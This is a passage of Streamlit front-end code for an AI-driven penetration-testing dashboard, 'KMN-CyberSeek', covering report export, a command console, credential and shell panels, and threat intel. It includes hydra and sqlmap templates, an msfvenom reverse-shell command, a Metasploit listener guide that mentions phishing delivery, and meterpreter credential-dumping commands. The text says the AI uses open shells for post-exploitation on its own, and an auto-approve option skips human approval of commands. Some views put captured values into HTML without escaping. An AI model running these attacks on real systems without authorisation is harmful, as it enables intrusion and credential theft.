                "vulnerabilities": session_details.get("vulnerabilities", []),
                "commands_executed": session_details.get("commands_executed", []),
                "ai_decisions": session_details.get("ai_decisions", []),
                "discovered_services": session_details.get("discovered_services", []),
                "credentials": session_details.get("credentials", []),
            }
            st.session_state[_json_key] = _json.dumps(payload, indent=2, default=str)
        if st.session_state.get(_json_key):
            st.download_button(
                label="💾 Save JSON",
                data=st.session_state[_json_key],
                file_name=f"kmn_report_{sid[:12]}.json",
                mime="application/json",
                use_container_width=True,
                key=f"dl_json_{sid}",
            )

    # ── PDF export ─────────────────────────────────────────────────────────
    with col2:
        if st.button("📊 Export as PDF", use_container_width=True):
            with st.spinner("Generating PDF…"):
                try:
                    resp = api_session.get(f"{API_BASE}/sessions/{sid}/report/pdf", timeout=120)
                    if resp.status_code == 200:
                        st.session_state[_pdf_key] = resp.content
                    elif resp.status_code == 501:
                        st.session_state.pop(_pdf_key, None)
                        st.warning("fpdf2 not installed on backend. Run: pip install fpdf2")
                    else:
                        st.session_state.pop(_pdf_key, None)
                        st.error(f"PDF generation failed ({resp.status_code}): {resp.text[:200]}")
                except Exception as e:
                    st.session_state.pop(_pdf_key, None)
                    st.error(f"Could not reach backend: {e}")
        if st.session_state.get(_pdf_key):
            st.download_button(
                label="💾 Save PDF",
                data=st.session_state[_pdf_key],
                file_name=f"kmn_report_{sid[:12]}.pdf",
                mime="application/pdf",
                use_container_width=True,
                key=f"dl_pdf_{sid}",
            )

    # ── HTML report export ─────────────────────────────────────────────────
    with col3:
        if st.button("🌐 Export as HTML", use_container_width=True):
            vulns = session_details.get("vulnerabilities", [])
            services = session_details.get("discovered_services", [])
            creds = session_details.get("credentials", [])
            cmds = session_details.get("commands_executed", [])

            _rc = {"high": "#d32f2f", "medium": "#f57f17", "low": "#2e7d32"}
            _risk_order = {"high": 0, "medium": 1, "low": 2}

            def _he(value):
                return html.escape(str(value if value is not None else ""))

            def _vuln_row(v):
                rl = v.get("risk_level", "")
                color = _rc.get(rl, "#555")
                return (
                    f"<tr><td style='color:{_he(color)}'><b>{_he(rl).upper()}</b></td>"
                    f"<td>{_he(v.get('name'))}</td><td>{_he(v.get('host'))}</td>"
                    f"<td>{_he(v.get('port'))}</td><td>{_he(v.get('service'))}</td></tr>"
                )

            def _cred_row(c):
                secret = "*" * 8 if c.get("secret_type") == "password" else c.get("secret", "")[:30]
                return (
                    f"<tr><td>{_he(c.get('username'))}</td><td><code>{_he(secret)}</code></td>"
                    f"<td>{_he(c.get('secret_type'))}</td><td>{_he(c.get('service'))}</td></tr>"
                )

            def _cmd_row(c):
                ok = "✓" if c.get("success") else "✗"
                return (
                    f"<tr><td>{ok}</td>"
                    f"<td><code>{_he(c.get('command','')[:120])}</code></td>"
                    f"<td>{_he(c.get('timestamp'))}</td></tr>"
                )

            vuln_rows = "".join(
                _vuln_row(v)
                for v in sorted(vulns, key=lambda x: _risk_order.get(x.get("risk_level", ""), 3))
            )
            svc_rows = "".join(
                f"<tr><td>{_he(s.get('host'))}</td><td>{_he(s.get('port'))}</td>"
                f"<td>{_he(s.get('service'))}</td><td>{_he(s.get('version'))}</td></tr>"
                for s in services[:50]
            )
            cred_rows = "".join(_cred_row(c) for c in creds)
            cmd_rows  = "".join(_cmd_row(c)  for c in cmds[-30:])

            html_report = f"""<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8">
<title>KMN-CyberSeek Report — {_he(session_details.get('target_ip'))}</title>
<style>
  body{{font-family:sans-serif;margin:2rem;color:#222;}}
  h1{{background:#1a237e;color:#fff;padding:1rem;border-radius:4px;}}
  h2{{background:#37474f;color:#fff;padding:.5rem .8rem;border-radius:3px;margin-top:2rem;}}
  table{{border-collapse:collapse;width:100%;margin-bottom:1rem;}}
  th{{background:#eceff1;text-align:left;padding:.4rem .6rem;border:1px solid #ccc;}}
  td{{padding:.35rem .6rem;border:1px solid #ddd;font-size:.9em;}}
  .meta td:first-child{{font-weight:bold;width:160px;}}
  footer{{margin-top:3rem;font-size:.8em;color:#888;border-top:1px solid #ddd;padding-top:.5rem;}}
</style></head>
<body>
<h1>KMN-CyberSeek &mdash; Penetration Test Report</h1>
<table class="meta">
  <tr><td>Session ID</td><td>{sid[:12]}</td></tr>
  <tr><td>Target</td><td>{_he(session_details.get('target_ip','—'))}</td></tr>
  <tr><td>Status</td><td>{_he(session_details.get('status','—'))}</td></tr>
  <tr><td>Started</td><td>{_he(session_details.get('created_at','—'))}</td></tr>
  <tr><td>Vulns (H/M/L)</td><td>{sum(1 for v in vulns if v.get("risk_level")=="high")} / {sum(1 for v in vulns if v.get("risk_level")=="medium")} / {sum(1 for v in vulns if v.get("risk_level")=="low")}</td></tr>
</table>
<h2>Vulnerabilities ({len(vulns)})</h2>
<table><tr><th>Risk</th><th>Name</th><th>Host</th><th>Port</th><th>Service</th></tr>{vuln_rows or "<tr><td colspan='5'>None found</td></tr>"}</table>
<h2>Discovered Services ({len(services)})</h2>
<table><tr><th>Host</th><th>Port</th><th>Service</th><th>Version</th></tr>{svc_rows or "<tr><td colspan='4'>None</td></tr>"}</table>
<h2>Credentials ({len(creds)})</h2>
<table><tr><th>Username</th><th>Secret</th><th>Type</th><th>Service</th></tr>{cred_rows or "<tr><td colspan='4'>None captured</td></tr>"}</table>
<h2>Commands Log (last 30)</h2>
<table><tr><th>OK</th><th>Command</th><th>Timestamp</th></tr>{cmd_rows or "<tr><td colspan='3'>None</td></tr>"}</table>
<footer>Generated by KMN-CyberSeek &mdash; FOR AUTHORISED USE ONLY</footer>
</body></html>"""
            st.session_state[_html_key] = html_report
        if st.session_state.get(_html_key):
            st.download_button(
                label="💾 Save HTML",
                data=st.session_state[_html_key],
                file_name=f"kmn_report_{sid[:12]}.html",
                mime="text/html",
                use_container_width=True,
                key=f"dl_html_{sid}",
            )


def show_command_console():
    """Command console for manual execution."""
    st.markdown("<h1 class='main-header'>💻 Command Console</h1>", unsafe_allow_html=True)

    if not check_backend_health():
        st.error("Backend is not available. Please start the FastAPI server.")
        return

    # Session selection
    sessions = get_sessions()
    if not sessions:
        st.info("👈 Please click on 'New Session' in the sidebar navigation to get started.")
        return

    session_options = {s['session_id']: f"{s['target_ip']} ({s['status']})" for s in sessions}
    selected_session = st.selectbox(
        "Select Session:",
        options=list(session_options.keys()),
        format_func=lambda x: session_options[x],
        key="command_console_session_select"
    )

    if selected_session:
        st.session_state.selected_session = selected_session

        # Fetch real session data using get_session_details as requested
        session_details = get_session_details(selected_session)
        if not session_details:
            st.error("Failed to load session details. Please try again.")
            return

        # Extract base info securely to avoid KeyErrors
        base_info = session_details.get('session', session_details)

        # Command input
        st.markdown("### ⌨️ Command Input")

        col1, col2 = st.columns([3, 1])

        with col1:
            command = st.text_input(
                "Enter command:",
                placeholder="nmap -sV 192.168.1.1",
                label_visibility="collapsed"
            )

        with col2:
            auto_approve = st.checkbox("Auto-approve", value=False,
                                       help="Execute immediately. Uncheck to queue for manual approval.")

        # Execute button
        execute_clicked = st.button("▶️ Execute Command", type="primary", use_container_width=True)
        if execute_clicked and command:
            with st.spinner("Executing command..."):
                result = execute_command(selected_session, command, auto_approve)

                if result:
                    if result.get('status') == 'pending_approval':
                        st.warning(f"Command requires approval. Command ID: {result.get('command_id')}")
                        st.session_state.pending_commands[result.get('command_id')] = {
                            'session_id': selected_session,
                            'command': command
                        }
                    else:
                        st.success(f"Command executed successfully!")
                        # Add to history
                        st.session_state.command_history.append({
                            'timestamp': datetime.now().isoformat(),
                            'session_id': selected_session,
                            'command': command,
                            'result': result
                        })
                    st.rerun()  # Refresh UI immediately after execution
                else:
                    st.error("Failed to execute command. Check backend logs.")
                    st.rerun()

        st.markdown("---")

        # Terminal output - Show real output from most recent command
        st.markdown("### 📟 Terminal Output")

        # Display actual command output from the most recent command in session details
        if session_details:
            commands_executed = session_details.get('commands_executed', [])
            if commands_executed:
                # Find the most recent command (assuming commands are ordered chronologically)
                most_recent = commands_executed[-1]
                terminal_output = f"$ {most_recent.get('command', 'Unknown command')}\n"
                output = most_recent.get('output', '')
                if output:
                    terminal_output += f"Output:\n{output}"
                error = most_recent.get('error', '')
                if error:
                    terminal_output += f"\n\nError:\n{error}"
                if not output and not error:
                    terminal_output += "No output captured."
                
                # Add status and return code info
                success = most_recent.get('success', False)
                return_code = most_recent.get('return_code', 'N/A')
                status_line = f"\n\n[Status: {'✅ Success' if success else '❌ Failed'} | Return Code: {return_code}]"
                terminal_output += status_line
            else:
                terminal_output = "No commands executed yet. Enter a command above to see output here."
        else:
            terminal_output = "Failed to load session details."

        st.code(terminal_output, language="text")

        # Command history - real data from session details using session_details.get('commands_executed', [])
        st.markdown("---")
        st.markdown("### 📜 Recent Commands")

        if session_details:
            commands_executed = session_details.get('commands_executed', [])
            if commands_executed:
                # Show last 5 commands in reverse order (most recent first)
                for cmd in reversed(commands_executed[-5:]):
                    success = cmd.get('success', False)
                    status_icon = "✅" if success else "❌"
                    command_preview = cmd.get('command', 'Unknown command')
                    timestamp = cmd.get('timestamp', 'Unknown time')

                    with st.expander(f"{status_icon} {timestamp} - {command_preview[:50]}..."):
                        st.markdown(f"**Command:** `{command_preview}`")
                        st.markdown(f"**Status:** {'Success' if success else 'Failed'}")
                        st.markdown(f"**Timestamp:** {timestamp}")
                        st.markdown(f"**Return Code:** {cmd.get('return_code', 'N/A')}")
                        if cmd.get('output'):
                            st.markdown("**Output:**")
                            st.code(cmd['output'][:1000] + ("..." if len(cmd['output']) > 1000 else ""), language="text")
                        if cmd.get('error'):
                            st.markdown("**Error:**")
                            st.code(cmd['error'][:1000] + ("..." if len(cmd['error']) > 1000 else ""), language="text")
            else:
                st.info("No commands have been executed for this session yet.")
        else:
            st.info("Failed to load command history.")

        # Common commands quick buttons
        st.markdown("---")
        st.markdown("### ⚡ Quick Commands")

        # Get target IP from session details to use in commands - try multiple sources
        target_ip = ''
        target_domain = ''
        target_ip_sources = [
            (base_info, 'target_ip'),
            (session_details, 'target_ip'),
            (base_info, 'ip'),
            (session_details, 'ip')
        ]
        
        target_domain_sources = [
            (base_info, 'target_domain'),
            (session_details, 'target_domain'),
            (base_info, 'domain'),
            (session_details, 'domain')
        ]

        for source_dict, key in target_ip_sources:
            if source_dict and source_dict.get(key):
                target_ip = source_dict.get(key)
                break
        
        for source_dict, key in target_domain_sources:
            if source_dict and source_dict.get(key):
                target_domain = source_dict.get(key)
                break

        # Use domain if available, otherwise IP
        target = target_domain if target_domain else target_ip

        # Warn if no target found
        if not target:
            st.warning("⚠️ No target IP or domain found in session details. Quick commands are disabled.")
            # Try to get from session selection if available
            if selected_session:
                st.info(f"Session ID: {selected_session}")

        quick_commands = [
            {"name": "Nmap Quick Scan", "command": f"nmap -T4 -F {target}", "description": "Fast scan of top 100 ports"},
            {"name": "Service Detection", "command": f"nmap -sV {target}", "description": "Detect service versions"},
            {"name": "Vulnerability Scan", "command": f"nmap --script vuln {target}", "description": "Run vulnerability scripts"},
            {"name": "Directory Enumeration", "command": f"dirb http://{target}", "description": "Find web directories"},
            {"name": "SSL Scan", "command": f"sslscan {target}", "description": "Check SSL/TLS configuration"},
        ]

        cols = st.columns(3)
        for idx, qcmd in enumerate(quick_commands):
            with cols[idx % 3]:
                # Disable button if no target is available
                if st.button(
                    qcmd["name"], 
                    use_container_width=True, 
                    help=qcmd["description"] if target else "Disabled: No target IP/domain found",
                    key=f"quick_cmd_{idx}",
                    disabled=not target
                ):
                    # Actually execute the quick command using execute_command as requested
                    with st.spinner(f"Executing {qcmd['name']}..."):
                        result = execute_command(selected_session, qcmd["command"], False)
                        if result:
                            if result.get('status') == 'pending_approval':
                                st.warning(f"Command requires approval. Command ID: {result.get('command_id')}")
                                st.session_state.pending_commands[result.get('command_id')] = {
                                    'session_id': selected_session,
                                    'command': qcmd["command"]
                                }
                                st.success(f"{qcmd['name']} submitted for approval!")
                            else:
                                st.success(f"{qcmd['name']} executed successfully!")
                            st.rerun()  # Refresh UI immediately
                        else:
                            st.error(f"Failed to execute {qcmd['name']}.")
                            st.rerun()

        # Custom command templates
        with st.expander("🔧 Custom Command Templates"):
            template = st.selectbox(
                "Select template:",
                ["SSH Brute Force", "SMB Enumeration", "Web Fuzzing", "SQL Injection Test"]
            )

            if template == "SSH Brute Force":
                st.code("hydra -l {username} -P {wordlist} ssh://{target}", language="bash")
            elif template == "SMB Enumeration":
                st.code("enum4linux -a {target}", language="bash")
            elif template == "Web Fuzzing":
                st.code("ffuf -w /usr/share/wordlists/dirb/common.txt -u http://{target}/FUZZ", language="bash")
            elif template == "SQL Injection Test":
                st.code("sqlmap -u 'http://{target}/page.php?id=1' --batch", language="bash")


def show_credentials(session_details: Dict):
    """🔑 Credentials tab - auto-captured username/secret pairs from tool output."""
    session_id = session_details.get("session_id")
    # Prefer fresh API data (captures anything since the report was last fetched)
    credentials = get_credentials_api(session_id) if session_id else []
    # Fall back to whatever came with the session_details dict
    if not credentials:
        credentials = session_details.get("credentials", [])

    if not credentials:
        st.info(
            "No credentials captured yet. Run brute-force tools (hydra, medusa, ncrack, "
            "crackmapexec) or credential-dump tools and any found username/password pairs "
            "will appear here automatically."
        )
        return

    passwords = [c for c in credentials if c.get("secret_type") != "hash"]
    hashes = [c for c in credentials if c.get("secret_type") == "hash"]

    st.success(f"🎯 {len(passwords)} password(s) and {len(hashes)} hash(es) captured")

    if passwords:
        st.markdown("#### 🔓 Cleartext Passwords")
        for cred in passwords:
            service = cred.get("service") or "unknown"
            host = cred.get("host") or ""
            st.markdown(f"""
            <div class='command-card high-risk'>
                <strong>Username:</strong> <code>{cred['username']}</code> &nbsp;
                <strong>Password:</strong> <code>{cred['secret']}</code><br>
                <strong>Service:</strong> {service} &nbsp; <strong>Host:</strong> {host}<br>
                <small>Captured: {cred.get('discovered_at','?')[:19]}</small>
            </div>
            """, unsafe_allow_html=True)
            if cred.get("source_command"):
                with st.expander("Source command"):
                    st.code(cred["source_command"], language="bash")

    if hashes:
        st.markdown("#### 🔒 Hashes (not yet cracked)")
        for cred in hashes:
            st.markdown(f"""
            <div class='command-card medium-risk'>
                <strong>Username:</strong> <code>{cred['username']}</code><br>
                <strong>Hash:</strong> <code style='word-break:break-all'>{cred['secret']}</code><br>
                <small>Captured: {cred.get('discovered_at','?')[:19]}</small>
            </div>
            """, unsafe_allow_html=True)


def show_shells(session_details: Dict):
    """Shell Sessions tab — manage multi/handler listeners and interact with
    active meterpreter / reverse-shell sessions obtained during exploitation."""
    session_id = session_details.get("session_id", "")

    st.markdown("## 🐚 Shell Sessions")
    st.caption(
        "Start a Metasploit multi/handler to catch incoming shells. "
        "Once a session connects, you can run commands directly from here. "
        "The AI is also notified of active shells and will use them for post-exploitation."
    )

    # ── Section 1: Start / manage handlers ───────────────────────────────────
    st.markdown("### 🎧 Listeners (multi/handler)")

    with st.expander("➕ Start New Listener", expanded=True):
        suggested_lhost = get_local_ip_suggestion()
        with st.form("start_handler_form", clear_on_submit=False):
            hc1, hc2 = st.columns([2, 1])
            with hc1:
                lhost = st.text_input("LHOST (your IP)", value=suggested_lhost,
                                      placeholder="192.168.1.50")
            with hc2:
                lport = st.number_input("LPORT", value=4444, min_value=1, max_value=65535, step=1)

            from core.shell_manager import COMMON_PAYLOADS
            payload = st.selectbox("Payload", COMMON_PAYLOADS)

            # Show matching msfvenom command for convenience
            if lhost:
                target_os = "windows" if "windows" in payload else "linux"
                msfv_ext  = "exe" if target_os == "windows" else "elf"
                st.code(
                    f"msfvenom -p {payload} LHOST={lhost} LPORT={lport} "
                    f"-f {msfv_ext} -o /tmp/shell.{msfv_ext}",
                    language="bash",
                )

            if st.form_submit_button("🚀 Start Listener", type="primary"):
                if not lhost:
                    st.error("Enter LHOST first.")
                else:
                    result = start_handler(session_id, lhost, int(lport), payload)
                    if result.get("handler"):
                        st.success(
                            f"Handler started — listening on {lhost}:{lport} "
                            f"({payload}). Waiting for connection…"
                        )
                        time.sleep(0.5)
                        st.rerun()
                    else:
                        st.error("Failed to start handler. Check backend logs.")

    # Active handlers
    handlers = get_handlers(session_id)
    if handlers:
        for h in handlers:
            s_count = h.get("session_count", 0)
            status  = h.get("status", "unknown")
            icon    = "🟢" if status == "listening" else "🔴" if status == "stopped" else "🟡"
            with st.expander(
                f"{icon} {h['lhost']}:{h['lport']} — {h['payload']} "
                f"[{status}] · {s_count} session(s)",
                expanded=(status == "listening"),
            ):
                st.markdown(f"**Handler ID:** `{h['handler_id']}`")
                st.markdown(f"**Started:** {(h.get('started_at') or '')[:19]}")
                if status not in ("stopped",):
                    if st.button(f"⏹️ Stop Handler", key=f"stop_{h['handler_id']}",
                                 use_container_width=True):
                        stop_handler(session_id, h["handler_id"])
                        time.sleep(0.3)
                        st.rerun()
    else:
        st.info("No handlers running. Start one above to receive incoming connections.")

    st.markdown("---")

    # ── Section 2: Active shell sessions ─────────────────────────────────────
    st.markdown("### 💻 Active Shell Sessions")

    shells = get_shell_sessions(session_id)
    if not shells:
        st.info(
            "No shell sessions yet. Once a target connects to your listener, "
            "the session appears here automatically."
        )
    else:
        for sh in shells:
            _type = sh.get("type", "shell")
            _icon = "🟣" if _type == "meterpreter" else "🟤"
            _label = (
                f"{_icon} {_type.title()} · Session {sh['msf_id']} · "
                f"{sh.get('target_ip','?')} · {sh.get('status','?')}"
            )
            with st.expander(_label, expanded=True):
                mc1, mc2, mc3 = st.columns(3)
                mc1.metric("Type", _type.title())
                mc2.metric("MSF Session ID", sh["msf_id"])
                mc3.metric("Status", sh.get("status", "?").upper())

                st.markdown(
                    f"**Target:** `{sh.get('target_ip','?')}` &nbsp;|&nbsp; "
                    f"**Opened:** {(sh.get('opened_at') or '')[:19]} &nbsp;|&nbsp; "
                    f"**Last active:** {(sh.get('last_active') or '')[:19]}",
                    unsafe_allow_html=True,
                )

                st.markdown("#### Run Command")

                # Quick-action buttons for common post-exploitation commands
                qa_cols = st.columns(4)
                quick_cmds = [
                    ("👤 whoami", "whoami"),
                    ("🖥️ sysinfo", "sysinfo" if _type == "meterpreter" else "uname -a && id"),
                    ("🌐 ipconfig", "ipconfig" if "windows" in sh.get("payload","") else "ip addr"),
                    ("📋 ps", "ps" if _type == "meterpreter" else "ps aux | head -20"),
                ]
                for i, (label, cmd) in enumerate(quick_cmds):
                    with qa_cols[i]:
                        if st.button(label,
                                     key=f"qa_{sh['shell_id']}_{i}",
                                     use_container_width=True):
                            st.session_state[f"shell_cmd_{sh['shell_id']}"] = cmd

                # Command input
                cmd_key   = f"shell_cmd_{sh['shell_id']}"
                cmd_input = st.text_input(
                    "Command",
                    value=st.session_state.get(cmd_key, ""),
                    key=f"cmd_input_{sh['shell_id']}",
                    placeholder="whoami / sysinfo / getuid / hashdump / run post/multi/recon/local_exploit_suggester",
                )

                if st.button("▶️ Execute", key=f"exec_{sh['shell_id']}", type="primary"):
                    if cmd_input.strip():
                        with st.spinner("Running…"):
                            out = exec_shell_command(
                                session_id, sh["handler_id"], sh["msf_id"], cmd_input.strip()
                            )
                        st.markdown("**Output:**")
                        st.code(out, language="text")
                        st.session_state[cmd_key] = ""
                        st.rerun()
                    else:
                        st.warning("Enter a command first.")

                # Command history
                history = get_shell_history(session_id, sh["handler_id"], sh["msf_id"])
                if history:
                    st.markdown("#### Command History")
                    for entry in reversed(history[-10:]):
                        with st.expander(
                            f"$ {entry.get('command','')} "
                            f"— {(entry.get('timestamp',''))[:19]}",
                            expanded=False,
                        ):
                            st.code(entry.get("output", ""), language="text")

    st.markdown("---")

    # ── Section 3: Usage guidance ─────────────────────────────────────────────
    with st.expander("📖 How to use shells", expanded=False):
        st.markdown("""
**Workflow:**

1. **Start listener** — pick LHOST (your Kali IP), LPORT (e.g. 4444), and payload matching the target OS.
2. **Copy the msfvenom command** shown above, generate the payload on your Kali machine, and deliver it to the target (via exploit, file upload, phishing, etc.).
3. **Wait for connection** — when the target runs the payload, the session appears in "Active Shell Sessions" above.
4. **Interact** — use quick-action buttons or type commands directly. For meterpreter use meterpreter commands (`sysinfo`, `getuid`, `hashdump`, `run post/...`). For plain shells use OS commands.

**Useful meterpreter commands:**
```
sysinfo                              # OS info
getuid                               # current user
getsystem                            # try to escalate to SYSTEM
hashdump                             # dump NTLM hashes (requires SYSTEM)
run post/multi/recon/local_exploit_suggester   # privesc suggestions
run post/windows/gather/credentials/credential_collector
run post/windows/gather/enum_domain
upload /tmp/winpeas.exe C:\\\\Temp\\\\winpeas.exe
shell                                # drop to cmd.exe
```

**The AI knows about open shells** — once a session connects, the AI will use it automatically for post-exploitation commands in subsequent analysis cycles.
        """)


def show_threat_intel():
    """Threat Intel page - structured DB findings + AI-directed open-web research cache."""
    st.markdown("<h1 class='main-header'>🔬 Threat Intel</h1>", unsafe_allow_html=True)

    if not check_backend_health():
        st.error("Backend is not available. Please start the FastAPI server.")
        return

    # ── Section 1: Structured findings from the vulnerabilities DB ────────────
    st.markdown("### 📊 Structured Vulnerability Database")
    st.caption(
        "Findings collected by the scan pipeline from verified sources: "
        "NIST NVD API, local ExploitDB (searchsploit), and Nmap NSE vuln scripts. "
        "These are attached to real scan sessions — not web research."
    )

    db_col1, db_col2, db_col3 = st.columns(3)
    with db_col1:
        src_filter = st.selectbox(
            "Source", ["All", "nvd", "searchsploit", "nmap-vuln-script", "vulners"],
            key="ti_src_filter"
        )
    with db_col2:
        risk_filter = st.selectbox(
            "Risk level", ["All", "high", "medium", "low", "unknown"],
            key="ti_risk_filter"
        )
    with db_col3:
        svc_filter = st.text_input("Service (substring)", key="ti_svc_filter", placeholder="e.g. http")

    db_vulns = get_all_vulnerabilities(
        source_tool=None if src_filter == "All" else src_filter,
        service=svc_filter.strip() or None,
        risk_level=None if risk_filter == "All" else risk_filter,
    )

    if not db_vulns:
        st.info(
            "No structured findings yet. Run a session scan — the pipeline automatically "
            "queries NVD and searchsploit per discovered service and stores results here."
        )
    else:
        # Counts by risk
        high_n   = sum(1 for v in db_vulns if v.get("risk_level") == "high")
        medium_n = sum(1 for v in db_vulns if v.get("risk_level") == "medium")
        low_n    = sum(1 for v in db_vulns if v.get("risk_level") == "low")
        mc1, mc2, mc3, mc4 = st.columns(4)
        mc1.metric("Total", len(db_vulns))
        mc2.metric("🔴 High", high_n)
        mc3.metric("🟠 Medium", medium_n)
        mc4.metric("🟢 Low", low_n)

        # Source trust badges
        _SOURCE_BADGE = {
            "nvd":             "✅ NVD (NIST)",
            "searchsploit":    "🗃️ ExploitDB",
            "nmap-vuln-script":"🔍 Nmap NSE",
            "vulners":         "🌐 Vulners",
        }
        _RISK_ICON = {"high": "🔴", "medium": "🟠", "low": "🟢"}
        risk_order = {"high": 0, "medium": 1, "low": 2, "unknown": 3}
        sorted_db = sorted(db_vulns, key=lambda v: (risk_order.get(v.get("risk_level"), 3), v.get("discovered_at", "")))

        for v in sorted_db:
            risk      = v.get("risk_level", "unknown")
            risk_icon = _RISK_ICON.get(risk, "⬜")
            src_badge = _SOURCE_BADGE.get(v.get("source_tool", ""), v.get("source_tool", "unknown"))
            cve_ids   = v.get("cve_ids") or []
            cve_label = ", ".join(cve_ids) if cve_ids else "No CVE"
            cvss_str  = f" · CVSS {v['cvss_score']:.1f}" if v.get("cvss_score") is not None else ""
            target    = v.get("target_hostname") or v.get("target_ip") or v.get("host") or "?"
            port_str  = f":{v['port']}" if v.get("port") else ""
            label     = f"{risk_icon} {v.get('name', 'Unnamed')} — {cve_label}{cvss_str}"

            with st.expander(label):
                st.markdown(f"""
                <div class='command-card {"high-risk" if risk=="high" else "medium-risk" if risk=="medium" else ""}'>
                    <strong>Source:</strong> {src_badge}<br>
                    <strong>Target:</strong> {target}{port_str} ({v.get('service') or '?'} {v.get('service_version') or ''})<br>
                    <strong>Risk:</strong> {risk.upper()}{cvss_str}<br>
                    <strong>CVE(s):</strong> {cve_label}<br>
                    <strong>Session:</strong> {v.get('session_name') or v.get('session_id', '?')}<br>
                    <strong>Discovered:</strong> {(v.get('discovered_at') or '')[:19]}
                </div>
                """, unsafe_allow_html=True)

                if v.get("description"):
                    st.markdown("**Description:**")
                    st.write(v["description"])

                refs = v.get("reference_urls") or []
                if refs:
                    st.markdown("**References:**")
                    for url in refs:
                        st.markdown(f"- {url}")
                elif cve_ids:
                    src = v.get("source_tool", "")
                    if src == "nvd":
                        st.markdown(f"**NVD:** https://nvd.nist.gov/vuln/detail/{cve_ids[0]}")
                    elif src == "searchsploit":
                        st.markdown(f"**ExploitDB search:** https://www.exploit-db.com/search?cve={cve_ids[0].replace('CVE-','')}")

    st.markdown("---")

    # ── Section 2: AI-directed open-web research ──────────────────────────────
    st.markdown("### 🕸️ Open-Web Research Cache")
    st.warning(
        "⚠️ **Unverified by design.** The AI searches the open web and extracts vulnerability "
        "info with another AI call. Pages can be wrong, outdated, or misleading. "
        "Treat every result here as a lead to verify against NVD/CISA KEV — not a confirmed fact. "
        "This research runs independently of any live session."
    )

    with st.form("threat_intel_research_form"):
        topic = st.text_input(
            "Topic to research",
            placeholder="e.g. Apache httpd, WordPress plugins, latest critical CVEs 2026",
            help="The AI will search the web for this topic and extract any CVE/vulnerability info it finds."
        )
        submitted = st.form_submit_button("🔎 Research", type="primary")
        if submitted:
            if not topic.strip():
                st.error("Enter a topic first.")
            else:
                result = start_threat_intel_research(topic.strip())
                if result:
                    st.success(f"Research started for '{topic}'. Results appear below in a moment.")
                else:
                    st.error("Failed to start research. Check backend logs.")

    filter_topic = st.text_input("Filter by topic (optional)", key="ti_filter", placeholder="e.g. apache")
    findings = get_threat_intel(filter_topic.strip() if filter_topic else None)

    if not findings:
        st.info("No cached web-research findings yet. Research a topic above to get started.")
        return

    st.caption(f"{len(findings)} cached web-research finding(s)")

    for f in findings:
        cve_label = ", ".join(f.get("cve_ids") or []) or "No CVE ID extracted"
        with st.expander(f"🕸️ {f.get('title', 'Untitled')} — {cve_label}"):
            st.markdown(f"""
            <div class='command-card'>
                <strong>⚠️ Status:</strong> Unverified (web research)<br>
                <strong>Topic:</strong> {f.get('topic', 'N/A')}<br>
                <strong>CVE(s):</strong> {cve_label}<br>
                <strong>Affected Software:</strong> {f.get('affected_software') or 'Not specified'}<br>
                <strong>Severity (as reported):</strong> {f.get('severity') or 'Not specified'}<br>
                <strong>Discovered:</strong> {f.get('discovered_at', 'Unknown')}
            </div>
            """, unsafe_allow_html=True)

            if f.get("description"):
                st.markdown("**Description:**")
                st.write(f["description"])

            if f.get("source_url"):
                st.markdown(f"**Source:** [{f['source_url']}]({f['source_url']})")


def show_schedules():
    """Scheduled / recurring scans management page."""
    st.title("🕐 Scheduled Scans")

    # ── Create new schedule ────────────────────────────────────────────────
    with st.expander("➕ Create New Schedule", expanded=False):
        with st.form("new_schedule_form", clear_on_submit=True):
            col1, col2 = st.columns(2)
            with col1:
                sched_target = st.text_input("Target (IP / hostname / CIDR)", placeholder="192.168.1.0/24")
                sched_freq = st.selectbox("Frequency", ["once", "daily", "weekly"])
            with col2:
                sched_day = st.selectbox(
                    "Day of week (weekly only)",
                    ["monday", "tuesday", "wednesday", "thursday", "friday", "saturday", "sunday"],
                )
                sched_hour = st.number_input("Hour (0–23, local server time)", min_value=0, max_value=23, value=2)

            sched_note = st.text_input("Note / label (optional)", placeholder="Nightly prod sweep")
            submitted = st.form_submit_button("Schedule Scan")

            if submitted:
                if not sched_target:
                    st.error("Target is required.")
                else:
                    payload = {
                        "target": sched_target.strip(),
                        "frequency": sched_freq,
                        "day_of_week": sched_day if sched_freq == "weekly" else None,
                        "hour_of_day": int(sched_hour),
                        "note": sched_note.strip() or None,
                    }
                    result = create_schedule_api(payload)
                    if "error" in result:
                        st.error(f"Failed: {result['error']}")
                    else:
                        st.success(f"✅ Schedule created (ID {result.get('scan_id', '?')})")
                        st.rerun()

    st.divider()

    # ── List existing schedules ────────────────────────────────────────────
    schedules = get_schedules_api()

    if not schedules:
        st.info("No scheduled scans yet. Create one above.")
        return

    # Metrics row
    active_count = sum(1 for s in schedules if s.get("status") == "active")
    paused_count = sum(1 for s in schedules if s.get("status") == "paused")
    m1, m2, m3 = st.columns(3)
    m1.metric("Total Schedules", len(schedules))
    m2.metric("Active", active_count)
    m3.metric("Paused", paused_count)

    st.divider()

    for sched in schedules:
        sid = sched.get("scan_id") or sched.get("id")
        target = sched.get("target", "—")
        freq = sched.get("frequency", "—")
        day = sched.get("day_of_week") or "—"
        hour = sched.get("hour_of_day", 0)
        status = sched.get("status", "active")
        next_run = sched.get("next_run_at") or "—"
        last_run = sched.get("last_run_at") or "never"
        note = sched.get("note") or ""

        label = f"[{status.upper()}] {target}  •  {freq}"
        if note:
            label += f"  •  {note}"

        with st.expander(label, expanded=False):
            c1, c2 = st.columns(2)
            c1.markdown(f"**Target:** `{target}`")
            c1.markdown(f"**Frequency:** {freq}" + (f" ({day})" if freq == "weekly" else ""))
            c1.markdown(f"**Hour:** {hour:02d}:00")
            c2.markdown(f"**Status:** `{status}`")
            c2.markdown(f"**Next run:** {next_run}")
            c2.markdown(f"**Last run:** {last_run}")

            btn_col1, btn_col2 = st.columns(2)
            with btn_col1:
                if status == "active":
                    if st.button("⏸ Pause", key=f"pause_{sid}"):
                        if update_schedule_status_api(sid, "paused"):
                            st.success("Paused.")
                            st.rerun()
                        else:
                            st.error("Failed to pause.")
                else:
                    if st.button("▶ Resume", key=f"resume_{sid}"):
                        if update_schedule_status_api(sid, "active"):
                            st.success("Resumed.")
                            st.rerun()
                        else:
                            st.error("Failed to resume.")
            with btn_col2:
                if st.button("🗑 Delete", key=f"del_sched_{sid}"):
                    if update_schedule_status_api(sid, "deleted"):
                        st.success("Deleted.")
                        st.rerun()
                    else:
                        st.error("Failed to delete.")


def show_history():
    """Session History page - all sessions from DB including completed/failed ones.
    Unlike Active Sessions (in-memory only), this queries the DB directly so
    historical sessions survive backend restarts."""
